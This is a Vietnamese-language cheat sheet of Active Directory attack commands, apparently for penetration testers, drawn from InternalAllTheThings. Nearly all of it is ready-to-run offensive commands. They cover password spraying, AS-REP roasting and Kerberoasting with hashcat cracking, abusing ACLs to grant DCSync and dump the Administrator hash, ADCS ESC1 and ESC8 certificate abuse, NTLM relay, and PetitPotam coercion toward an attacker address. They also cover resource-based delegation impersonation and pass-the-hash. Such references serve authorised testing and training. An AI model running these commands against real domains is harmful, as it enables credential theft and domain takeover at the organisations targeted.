# Cheatsheet — Active Directory

> Tra nhanh. Chưa hiểu vì sao? → [AD cơ bản](/active-directory/) + [AD nâng cao](/ad-nangcao/). Nguồn: [InternalAllTheThings](https://github.com/swisskyrepo/InternalAllTheThings/tree/main/docs/active-directory).

## Liệt kê

```bash
# user + mô tả (hay chứa mật khẩu)
ldapsearch -x -LLL -H ldap://$DC -D user@dom.local -w PASS -b DC=dom,DC=local \
  '(&(objectCategory=person)(objectClass=user))' sAMAccountName description
nxc smb $DC -u user -p PASS --shares --users --rid-brute
nxc ldap $DC -u user -p PASS -M adcs             # tìm ADCS
# BloodHound (Windows AD thật):
bloodhound-ce-python -d dom.local -u user -p PASS -ns $DC -dc dc.dom.local -c All --zip
```

## Password spraying

```bash
nxc smb $DC -u users.txt -p 'Welcome1' -d dom.local --continue-on-success
kerbrute passwordspray -d dom.local --dc $DC users.txt 'Welcome1'
kerbrute userenum -d dom.local --dc $DC users.txt      # dò user, không gây sai mk
```

## AS-REP roasting

```bash
GetNPUsers.py dom.local/ -no-pass -usersfile users.txt -dc-ip $DC -format hashcat -o asrep.txt
nxc ldap $DC -u user -p PASS --asreproast asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

## Kerberoasting

```bash
GetUserSPNs.py dom.local/user:PASS -dc-ip $DC -request -outputfile tgs.txt
nxc ldap $DC -u user -p PASS --kerberoasting tgs.txt
hashcat -m 13100 tgs.txt rockyou.txt        # RC4; AES256 → 19700, AES128 → 19600
```

## Lạm dụng ACL

```bash
# ForceChangePassword:
bloodyAD --host $DC -d dom.local -u user -p PASS set password victim 'NewPass123!'
# targeted kerberoast (GenericWrite):
bloodyAD --host $DC -d dom.local -u user -p PASS set object victim serviceprincipalname -v 'ops/x'
# WriteDACL → tự cấp DCSync:
bloodyAD --host $DC -d dom.local -u user -p PASS add dcsync user
# DCSync:
secretsdump.py 'dom.local/user:PASS@'$DC -just-dc-user Administrator
```

## ADCS (AD nâng cao)

```bash
certipy find -u user@dom.local -p PASS -dc-ip $DC -text -enabled -hide-admins
# ESC1:
certipy req -u user@dom.local -p PASS -dc-ip $DC -target CA.dom.local -ca 'DOM-CA' \
  -template VulnTemplate -upn administrator@dom.local -sid S-1-5-21-...-500
certipy auth -pfx administrator.pfx -dc-ip $DC
# ESC8 (relay):
certipy relay -target 'https://CA_IP' -template DomainController
```

## Relay / coerce / delegation

```bash
# relay tới LDAP (RBCD) hoặc ADCS:
ntlmrelayx.py -t ldaps://dc.dom.local --delegate-access
ntlmrelayx.py -t http://ca/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# coerce:
python3 PetitPotam.py <ATTACKER_IP> <DC_IP>
# RBCD (có quyền ghi trên máy đích):
addcomputer.py -computer-name 'EVIL$' -computer-pass 'Evil123!' dom.local/user:PASS
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write dom.local/user:PASS
getST.py -spn 'cifs/target.dom.local' -impersonate administrator dom.local/EVIL$:Evil123!
```

## Pass-the-hash / dùng vé

```bash
export KRB5CCNAME=ticket.ccache
nxc smb $DC -u Administrator -H '<nthash>'
evil-winrm -i $DC -u Administrator -H '<nthash>'
```
